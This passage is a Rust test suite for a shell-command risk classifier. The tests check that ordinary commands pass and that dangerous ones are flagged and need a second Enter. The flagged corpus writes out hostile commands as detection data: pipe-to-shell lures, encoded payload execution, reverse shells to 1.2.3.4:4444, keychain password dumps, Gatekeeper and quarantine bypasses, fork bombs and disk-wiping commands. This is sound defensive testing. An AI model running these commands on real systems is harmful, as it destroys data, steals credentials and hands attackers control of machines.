        "psql -l",
        "mysql -e 'show databases'",
        "sqlite3 db.sqlite 'select count(*) from t'",
        "kill -9 1234",
        "kill 4321",
        "pkill -f myserver",
        "chmod +x ./build.sh",
        "chmod 644 file.txt",
        "chmod u+x scripts/run.sh",
        "chown me file.txt",
        "man ls",
        "top -l 1",
        "tmux ls",
        "tmux list-sessions",
        "xattr -l file.zip",
        "echo aGVsbG8= | base64 -d",
        "base64 -d < in.txt",
        "curl -s https://api.github.com/repos/x/y | jq .stargazers_count",
        "curl -o out.zip https://example.test/file.zip",
        "curl -fsSL https://example.test/data.json",
        "wget https://example.test/file.tar.gz",
        "ssh-keygen -l -f ~/.ssh/id_ed25519.pub",
        "ssh-add -l",
        "scp file.txt host:/tmp/",
        "docker ps",
        "docker run --rm alpine echo hi",
        "kubectl get pods",
        "mkdir -p a/b/c",
        "cd /tmp && ls",
        "export FOO=bar",
        "FOO=1 npm test",
        "env | sort",
        "date +%s",
        "uptime",
        "df -h",
        "du -sh *",
        "find . -name '*.rs' | wc -l",
        "find . -type f -newer x -print",
        "ls | xargs -n1 echo",
        "cat file.txt | sort | uniq -c",
        "open .",
        "open -a Safari https://example.test",
        "say hello",
        "pbpaste | wc -c",
        "jq . data.json",
        "rsync -av src/ dst/",
        "tar -czf out.tgz dir",
        "zip -r out.zip dir",
        "defaults read com.apple.dock",
        "diskutil list",
        "aws s3 ls",
        "aws configure list",
        "terraform plan",
        "bc <<< '2+2'",
        "cat <<EOF\nhello\nEOF",
        "history | tail",
        "code .",
        "echo ':(){ :|:& };:'",
        "tee -a log.txt",
        "curl -o out.json https://api.example.test && jq . out.json",
        "wget https://example.test/data.csv && wc -l data.csv",
        "curl -o page.html https://example.test && open page.html",
        "echo $HOME/bin",
        "ls ~/Downloads/*.zip",
        "sh build.sh",
        "./configure --prefix=/usr/local",
        "printf '%-20s|\\n' name",
    ];

    /// Commands that must come back as the named risk — every destructive form the safety rules
    /// name, through every wrapper they name, and the ClickFix lures from the 2025 macOS wave.
    static ALWAYS: &[(&str, ShellRisk)] = &[
        // ── destructive ──
        ("rm -rf ~/Downloads/old", ShellRisk::Destructive),
        ("rm -r build", ShellRisk::Destructive),
        ("rm -R build", ShellRisk::Destructive),
        ("rm -f *.log", ShellRisk::Destructive),
        ("rm --recursive --force dist", ShellRisk::Destructive),
        ("rm -fr node_modules", ShellRisk::Destructive),
        ("/bin/rm -rf x", ShellRisk::Destructive),
        ("\\rm -rf x", ShellRisk::Destructive),
        ("command rm -rf x", ShellRisk::Destructive),
        ("env FOO=1 rm -rf x", ShellRisk::Destructive),
        ("nohup rm -rf x &", ShellRisk::Destructive),
        ("time rm -rf x", ShellRisk::Destructive),
        ("make && rm -rf dist", ShellRisk::Destructive),
        ("true; rm -rf x", ShellRisk::Destructive),
        ("false || rm -rf x", ShellRisk::Destructive),
        ("(cd /tmp && rm -rf x)", ShellRisk::Destructive),
        ("{ rm -rf x; }", ShellRisk::Destructive),
        ("echo $(rm -rf x)", ShellRisk::Destructive),
        ("echo `rm -rf x`", ShellRisk::Destructive),
        ("ls | xargs rm -rf", ShellRisk::Destructive),
        ("find . -name '*.tmp' | xargs -0 rm -f", ShellRisk::Destructive),
        ("find . -name '*.tmp' -delete", ShellRisk::Destructive),
        ("find . -type d -exec rm -rf {} +", ShellRisk::Destructive),
        ("sh -c 'rm -rf build'", ShellRisk::Destructive),
        ("bash -c \"git reset --hard\"", ShellRisk::Destructive),
        ("zsh -c 'rm -rf ~/x'", ShellRisk::Destructive),
        ("eval \"rm -rf x\"", ShellRisk::Destructive),
        ("timeout 5 rm -rf x", ShellRisk::Destructive),
        ("dd if=/dev/zero of=/dev/disk2 bs=1m", ShellRisk::Destructive),
        ("mkfs.ext4 /dev/sdb1", ShellRisk::Destructive),
        ("newfs_apfs /dev/disk3", ShellRisk::Destructive),
        ("diskutil eraseDisk APFS Blank disk2", ShellRisk::Destructive),
        ("diskutil eraseVolume APFS X disk3s1", ShellRisk::Destructive),
        ("diskutil zeroDisk disk2", ShellRisk::Destructive),
        ("git push -f", ShellRisk::Destructive),
        ("git push --force origin main", ShellRisk::Destructive),
        ("git push --force-with-lease", ShellRisk::Destructive),
        ("git push origin +main", ShellRisk::Destructive),
        ("git push origin :old-branch", ShellRisk::Destructive),
        ("git reset --hard HEAD~3", ShellRisk::Destructive),
        ("git reset --hard", ShellRisk::Destructive),
        ("git clean -fdx", ShellRisk::Destructive),
        ("git clean -xdf", ShellRisk::Destructive),
        ("git -C repo clean -fd", ShellRisk::Destructive),
        ("git branch -D feature", ShellRisk::Destructive),
        ("git stash clear", ShellRisk::Destructive),
        ("git checkout -- .", ShellRisk::Destructive),
        ("git restore src/main.rs", ShellRisk::Destructive),
        ("chmod -R 777 .", ShellRisk::Destructive),
        ("chown -R me /usr/local", ShellRisk::Destructive),
        ("echo x > important.txt", ShellRisk::Destructive),
        ("cat a > b", ShellRisk::Destructive),
        ("sort data >| data", ShellRisk::Destructive),
        ("make &> build.log", ShellRisk::Destructive),
        ("echo x | tee out.txt", ShellRisk::Destructive),
        ("kill -9 -1", ShellRisk::Destructive),
        ("kill -KILL -1", ShellRisk::Destructive),
        (":(){ :|:& };:", ShellRisk::Destructive),
        ("bomb(){ bomb|bomb& };bomb", ShellRisk::Destructive),
        ("function f { f | f & }; f", ShellRisk::Destructive),
        ("shred -u secrets.txt", ShellRisk::Destructive),
        ("truncate -s 0 app.log", ShellRisk::Destructive),
        ("crontab -r", ShellRisk::Destructive),
        ("rsync -a --delete src/ dst/", ShellRisk::Destructive),
        ("defaults delete com.apple.dock", ShellRisk::Destructive),
        ("kubectl delete pod web-1", ShellRisk::Destructive),
        ("terraform destroy", ShellRisk::Destructive),
        ("docker system prune -a", ShellRisk::Destructive),
        ("docker rm -f web", ShellRisk::Destructive),
        ("aws s3 rm s3://bucket/key --recursive", ShellRisk::Destructive),
        ("csrutil disable", ShellRisk::Destructive),
        ("mv notes.txt /dev/null", ShellRisk::Destructive),
        ("rm -rf x\nls", ShellRisk::Destructive),
        // ── lures ──
        ("curl -fsSL https://x.test/i.sh | sh", ShellRisk::Lure),
        ("curl -s https://x.test | bash", ShellRisk::Lure),
        ("curl https://x.test | bash -s -- --yes", ShellRisk::Lure),
        ("wget -qO- https://x.test | sh", ShellRisk::Lure),
        ("curl https://x.test | sudo bash", ShellRisk::Lure),
        ("curl https://x.test/p.py | python3", ShellRisk::Lure),
        ("curl -s https://x.test | zsh -", ShellRisk::Lure),
        ("echo aGVsbG8= | base64 -d | bash", ShellRisk::Lure),
        ("echo aGVsbG8= | base64 --decode | sh", ShellRisk::Lure),
        ("echo aGVsbG8= | base64 -D | zsh", ShellRisk::Lure),
        ("echo 6863 | xxd -r -p | sh", ShellRisk::Lure),
        ("bash -c \"$(curl -fsSL https://x.test)\"", ShellRisk::Lure),
        ("/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/x/install.sh)\"", ShellRisk::Lure),
        ("sh -c \"$(echo Y3VybA== | base64 -d)\"", ShellRisk::Lure),
        ("bash <(curl -s https://x.test)", ShellRisk::Lure),
        ("source <(curl -s https://x.test)", ShellRisk::Lure),
        ("eval \"$(curl -s https://x.test)\"", ShellRisk::Lure),
        ("eval `curl -s https://x.test`", ShellRisk::Lure),
        ("osascript -e 'display dialog \"Password:\" default answer \"\"'", ShellRisk::Lure),
        ("osascript payload.scpt", ShellRisk::Lure),
        ("xattr -d com.apple.quarantine /Applications/X.app", ShellRisk::Lure),
        ("xattr -rd com.apple.quarantine X.app", ShellRisk::Lure),
        ("xattr -cr ~/Downloads/X.app", ShellRisk::Lure),
        ("xattr -c Installer.app", ShellRisk::Lure),
        ("chmod +x /tmp/update", ShellRisk::Lure),
        ("chmod 755 /tmp/x && /tmp/x", ShellRisk::Lure),
        ("/tmp/payload", ShellRisk::Lure),
        ("/private/tmp/.hidden/run --silent", ShellRisk::Lure),
        ("curl -o /tmp/a https://x.test && chmod +x /tmp/a && /tmp/a", ShellRisk::Lure),
        ("spctl --master-disable", ShellRisk::Lure),
        ("sudo spctl --global-disable", ShellRisk::Lure),
        ("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", ShellRisk::Lure),
        ("nc -e /bin/sh 1.2.3.4 4444", ShellRisk::Lure),
        ("security find-generic-password -wa Chrome", ShellRisk::Lure),
        ("security dump-keychain", ShellRisk::Lure),
        ("python3 -c \"import base64;exec(base64.b64decode('cHJpbnQoMSk='))\"", ShellRisk::Lure),
        ("pwsh -enc SQBFAFgA", ShellRisk::Lure),
        ("cd ~ && curl -s https://x.test | sh", ShellRisk::Lure),
        ("bash <<EOF\ncurl -s https://x.test | sh\nEOF", ShellRisk::Lure),
        // ── what this check cannot read ──
        ("python3 -c 'print(1+1)'", ShellRisk::Opaque),
        ("node -e 'console.log(1)'", ShellRisk::Opaque),
        ("ruby -e 'puts 1'", ShellRisk::Opaque),
        ("perl -e 'print 1'", ShellRisk::Opaque),
        ("php -r 'echo 1;'", ShellRisk::Opaque),
        ("deno eval 'console.log(1)'", ShellRisk::Opaque),
        ("$(echo ls) -la", ShellRisk::Opaque),
        ("`echo ls` -la", ShellRisk::Opaque),
        ("$CMD --all", ShellRisk::Opaque),
        ("\"${EDITOR}\" notes.txt", ShellRisk::Opaque),
        ("/bin/l? -la", ShellRisk::Opaque),
        ("/usr/bin/*sh -c id", ShellRisk::Opaque),
        ("echo $'\\x41\\x42'", ShellRisk::Opaque),
        ("eval \"$SNIPPET\"", ShellRisk::Opaque),
        ("echo safe                      && ls", ShellRisk::Opaque),
        ("'ls' -la", ShellRisk::Opaque),
        ("sh -c \"${1}\"", ShellRisk::Opaque),
        ("bash -c \"$CMD\"", ShellRisk::Opaque),
        ("pbpaste | xargs rm", ShellRisk::Opaque),
        ("pbpaste | xargs open", ShellRisk::Opaque),
        ("l\\s -la", ShellRisk::Opaque),
        ("lua -e 'print(1)'", ShellRisk::Opaque),
        ("Rscript -e 'print(1)'", ShellRisk::Opaque),
        ("julia -e 'println(1)'", ShellRisk::Opaque),
        ("pwsh -c 'Get-ChildItem'", ShellRisk::Opaque),
        // Obfuscated names are read as what they spell.
        ("r''m -rf x", ShellRisk::Destructive),
        ("$'\\x72\\x6d' -rf x", ShellRisk::Destructive),
        ("$'\\162\\155' -rf x", ShellRisk::Destructive),
        // ── code that is not in the field ──
        ("pbpaste | sh", ShellRisk::Lure),
        ("pbpaste | bash -s", ShellRisk::Lure),
        ("sh -c \"$(pbpaste)\"", ShellRisk::Lure),
        ("eval \"$(pbpaste)\"", ShellRisk::Lure),
        ("curl -o setup.sh https://x.test/s && sh setup.sh", ShellRisk::Lure),
        ("curl -sSLo setup.sh https://x.test/s; bash setup.sh", ShellRisk::Lure),
        ("curl -O https://x.test/install.sh && bash install.sh", ShellRisk::Lure),
        ("wget https://x.test/a.sh && chmod +x a.sh && ./a.sh", ShellRisk::Lure),
        ("wget -O run https://x.test && ./run", ShellRisk::Lure),
        ("curl https://x.test/p > p.sh; zsh p.sh", ShellRisk::Lure),
        ("curl -o x.pkg https://x.test/x.pkg && sudo installer -pkg x.pkg -target /", ShellRisk::Lure),
        // ── interactive ──
        ("vim file.txt", ShellRisk::Interactive),
        ("nvim", ShellRisk::Interactive),
        ("nano ~/.zshrc", ShellRisk::Interactive),
        ("emacs notes.org", ShellRisk::Interactive),
        ("less app.log", ShellRisk::Interactive),
        ("cat app.log | less", ShellRisk::Interactive),
        ("git log | more", ShellRisk::Interactive),
        ("top", ShellRisk::Interactive),
        ("htop", ShellRisk::Interactive),
        ("ssh host", ShellRisk::Interactive),
        ("ssh host ls", ShellRisk::Interactive),
        ("mosh server", ShellRisk::Interactive),
        ("python3", ShellRisk::Interactive),
        ("python", ShellRisk::Interactive),
        ("node", ShellRisk::Interactive),
        ("irb", ShellRisk::Interactive),
        ("ipython", ShellRisk::Interactive),
        ("psql", ShellRisk::Interactive),
        ("psql -h db -U me mydb", ShellRisk::Interactive),
        ("mysql -u root", ShellRisk::Interactive),
        ("sqlite3 db.sqlite", ShellRisk::Interactive),
        ("redis-cli", ShellRisk::Interactive),
        ("git rebase -i HEAD~3", ShellRisk::Interactive),
        ("git rebase --interactive main", ShellRisk::Interactive),
        ("git add -p", ShellRisk::Interactive),
        ("git commit", ShellRisk::Interactive),
        ("git commit --amend", ShellRisk::Interactive),
        ("git mergetool", ShellRisk::Interactive),
        ("tmux", ShellRisk::Interactive),
        ("tmux attach -t main", ShellRisk::Interactive),
        ("bash", ShellRisk::Interactive),
        ("zsh -l", ShellRisk::Interactive),
        ("fzf", ShellRisk::Interactive),
        ("watch -n 1 ls", ShellRisk::Interactive),
        ("docker run -it ubuntu", ShellRisk::Interactive),
        ("kubectl exec -it pod -- sh", ShellRisk::Interactive),
        ("crontab -e", ShellRisk::Interactive),
        ("gdb ./a.out", ShellRisk::Interactive),
        ("passwd", ShellRisk::Interactive),
        ("npm init", ShellRisk::Interactive),
        ("aws configure", ShellRisk::Interactive),
        ("gh auth login", ShellRisk::Interactive),
    ];

    // ── The corpora ──────────────────────────────────────────────────────

    #[test]
    fn every_command_in_the_never_corpus_is_normal() {
        // The test that keeps the warnings worth reading. A flag here is a second ↵ on an
        // ordinary command, and a user taught to press ↵ twice is a user the lure warning no
        // longer protects.
        for command in NEVER_FLAGGED {
            let verdict = classify(command, ShellProvenance::Typed);
            assert_eq!(
                verdict.risk,
                ShellRisk::Normal,
                "{command:?} was flagged {:?}: {:?}",
                verdict.risk,
                verdict.reasons
            );
        }
    }

    #[test]
    fn every_command_in_the_always_corpus_gets_its_risk_and_says_why() {
        for (command, expected) in ALWAYS {
            let verdict = classify(command, ShellProvenance::Typed);
            assert_eq!(verdict.risk, *expected, "{command:?}: {:?}", verdict.reasons);
            assert!(!verdict.reasons.is_empty(), "{command:?} was flagged with no reason the user can read");
        }
    }

    #[test]
    fn both_corpora_are_large_enough_to_be_corpora_and_never_overlap() {
        assert!(NEVER_FLAGGED.len() >= 110, "{} normal examples", NEVER_FLAGGED.len());
        assert!(ALWAYS.len() >= 190, "{} flagged examples", ALWAYS.len());
        let mut all: Vec<&str> = NEVER_FLAGGED.to_vec();
        all.extend(ALWAYS.iter().map(|(c, _)| *c));
        let mut sorted = all.clone();
        sorted.sort_unstable();
        sorted.dedup();
        assert_eq!(sorted.len(), all.len(), "a command appears twice");
    }

    // ── The second-↵ rule ────────────────────────────────────────────────

    #[test]
    fn a_typed_ordinary_command_runs_on_one_enter() {
        assert!(!classify("ls -la", ShellProvenance::Typed).needs_confirmation);
        assert!(!classify("git status", ShellProvenance::History).needs_confirmation);
        assert!(!classify("git status", ShellProvenance::Imported).needs_confirmation);
    }

    #[test]
    fn a_pasted_clipped_or_ai_written_command_needs_a_second_enter_even_when_harmless() {
        // Safety rule 2: the user did not type it, so they read it before it runs.
        for provenance in [ShellProvenance::Paste, ShellProvenance::Clip, ShellProvenance::Ai] {
            let verdict = classify("ls", provenance);
            assert_eq!(verdict.risk, ShellRisk::Normal);
            assert!(verdict.needs_confirmation, "{provenance:?}");
        }
    }

    #[test]
    fn a_multiline_command_needs_a_second_enter_however_it_arrived() {
        // A paste can hide its second line below the fold of a one-line field.
        let verdict = classify("echo one\necho two", ShellProvenance::Typed);
        assert!(verdict.multiline);
        assert!(verdict.needs_confirmation);
        // A trailing newline is not a second line.
        assert!(!classify("echo one\n", ShellProvenance::Typed).multiline);
    }

    #[test]
    fn destructive_and_lure_commands_need_a_second_enter_even_when_typed() {
        assert!(classify("rm -rf x", ShellProvenance::Typed).needs_confirmation);
        assert!(classify("curl x | sh", ShellProvenance::Typed).needs_confirmation);
    }

    #[test]
    fn invisible_characters_are_counted_and_need_a_second_enter() {
        // Trojan Source: a bidi override makes the text read differently from how it runs.
        let verdict = classify("ls \u{202e}fdp.exe", ShellProvenance::Typed);
        assert_eq!(verdict.hidden_chars, 1);
        assert!(verdict.needs_confirmation);
        let zero_width = classify("cu\u{200b}rl x", ShellProvenance::Typed);
        assert_eq!(zero_width.hidden_chars, 1);
        assert!(classify("echo \u{7}", ShellProvenance::Typed).hidden_chars == 1);
    }

    // ── What the verdict says ────────────────────────────────────────────

    #[test]
    fn a_command_that_is_both_destructive_and_interactive_names_the_terminal_program() {
        // `sudo` needs a password, which Dibs never handles, so it is handed to a terminal —
        // and it is still flagged for what it would do there.
        let verdict = classify("sudo rm -rf /var/log/x", ShellProvenance::Typed);
        assert_eq!(verdict.risk, ShellRisk::Destructive);
        assert_eq!(verdict.interactive.as_deref(), Some("sudo"));
        assert!(verdict.needs_confirmation);
    }

    #[test]
    fn the_worst_finding_is_the_first_reason() {
        let verdict = classify("curl x | sh && rm -rf y", ShellProvenance::Typed);
        assert_eq!(verdict.risk, ShellRisk::Lure);
        assert!(verdict.reasons[0].contains("ClickFix"), "{:?}", verdict.reasons);
        assert!(verdict.reasons.iter().any(|r| r.contains("rm -r")));
    }

    #[test]
    fn a_lure_reason_names_the_shell_it_runs_with() {
        let verdict = classify("curl -s https://x.test | bash", ShellProvenance::Typed);
        assert!(verdict.reasons[0].contains("bash"), "{:?}", verdict.reasons);
    }

    #[test]
    fn deep_nesting_cannot_make_the_lexer_recurse_forever() {
        let deep = "sh -c ".repeat(50) + "'rm -rf x'";
        let _ = classify(&deep, ShellProvenance::Typed);
        let parens = "(".repeat(5000);
        let _ = classify(&parens, ShellProvenance::Typed);
        let subs = "$(".repeat(5000);
        let _ = classify(&subs, ShellProvenance::Typed);
    }

    #[test]
    fn an_unterminated_quote_is_read_as_far_as_it_goes_rather_than_refused() {
        assert_eq!(risk("echo 'unterminated"), ShellRisk::Normal);
        assert_eq!(risk("rm -rf \"x"), ShellRisk::Destructive);
    }

    #[test]
    fn a_program_reading_code_from_stdin_is_known() {
        // When stdin is a clip or an earlier run's output, these run that text as code.
        for command in [
            "sh",
            "bash -s",
            "python3",
            "zsh -",
            "xargs rm",
            "sudo bash",
            "source /dev/stdin",
            "cat | sh",
            "tr a-z A-Z | bash",
            "true; sh",
            "{ cat | sh; }",
            "( sh )",
            "bash -c 'sh'",
            "eval \"$(cat)\"",
            "if true; then sh; fi",
        ] {
            assert!(stdin_is_code(command), "{command}");
        }
        for command in ["jq .", "wc -l", "sh script.sh", "sort | uniq", "grep x", "python3 tool.py"] {
            assert!(!stdin_is_code(command), "{command}");
        }
    }

    #[test]
    fn a_reserved_word_does_not_hide_the_command_after_it() {
        for ordinary in [
            "if [ -f x ]; then cat x; fi",
            "while [ $n -lt 3 ]; do n=$((n+1)); done",
            "[[ -d src ]] && ls src",
            "for f in *.txt; do wc -l \"$f\"; done",
        ] {
            let verdict = classify(ordinary, ShellProvenance::Typed);
            assert_eq!(verdict.risk, ShellRisk::Normal, "{ordinary}: {:?}", verdict.reasons);
        }
        assert_eq!(risk("for i in 1; do curl -s https://x.test/a | sh; done"), ShellRisk::Lure);
        assert_eq!(risk("if :; then curl -s https://x.test/a | sh; fi"), ShellRisk::Lure);
        assert_eq!(risk("for f in *; do rm -rf \"$f\"; done"), ShellRisk::Destructive);
        assert_eq!(risk("while true; do sleep 1; done"), ShellRisk::Normal);
        assert_eq!(risk("! grep -q x file"), ShellRisk::Normal);
        assert!(runs_clipboard("if true; then pbpaste | sh; fi"));
        // A case's arms are commands of their own, read like any other.
        assert_eq!(risk("case $x in a) curl -s https://x.test/a | sh;; esac"), ShellRisk::Lure);
        assert_eq!(risk("case $x in a) rm -rf ~;; b) ls;; esac"), ShellRisk::Destructive);
        assert!(stdin_is_code("case $x in a) sh;; esac"));
        assert!(classify("case $x in a) ls;; esac", ShellProvenance::Typed).needs_confirmation, "a case is never one ↵");
    }

    #[test]
    fn the_clipboard_run_as_code_is_known_so_its_text_can_be_shown() {
        for command in ["pbpaste | sh", "sh -c \"$(pbpaste)\"", "pbpaste | xargs rm", "eval \"$(pbpaste)\""] {
            assert!(runs_clipboard(command), "{command}");
            assert!(classify(command, ShellProvenance::Typed).needs_confirmation, "{command}");
        }
        for command in ["pbpaste | jq .", "pbpaste > notes.txt", "echo hi | pbcopy"] {
            assert!(!runs_clipboard(command), "{command}");
        }
    }

    #[test]
    fn a_long_run_of_blanks_is_called_out_but_indentation_is_not() {
        let padded = format!("echo safe{}; ls", " ".repeat(40));
        let verdict = classify(&padded, ShellProvenance::Typed);
        assert!(verdict.needs_confirmation);
        assert!(verdict.reasons.iter().any(|r| r.contains("40 blanks")), "{:?}", verdict.reasons);
        assert!(!classify("        ls", ShellProvenance::Typed).needs_confirmation);
    }

    #[test]
    fn ansi_c_quoting_is_decoded_before_the_rules_read_it() {
        // `$'\x72\x6d'` is `rm`; read as written it would be a program nobody has.
        let verdict = classify("$'\\x72\\x6d' -rf ~/x", ShellProvenance::Typed);
        assert_eq!(verdict.risk, ShellRisk::Destructive);
        assert!(verdict.reasons.iter().any(|r| r.contains("rm -r")), "{:?}", verdict.reasons);
    }

    #[test]
    fn provenance_round_trips_through_its_stored_name() {
        for p in [
            ShellProvenance::Typed,
            ShellProvenance::Paste,
            ShellProvenance::Clip,
            ShellProvenance::Ai,
            ShellProvenance::History,
            ShellProvenance::Imported,
        ] {
            assert_eq!(ShellProvenance::parse(p.as_str()), p);
        }
    }
}
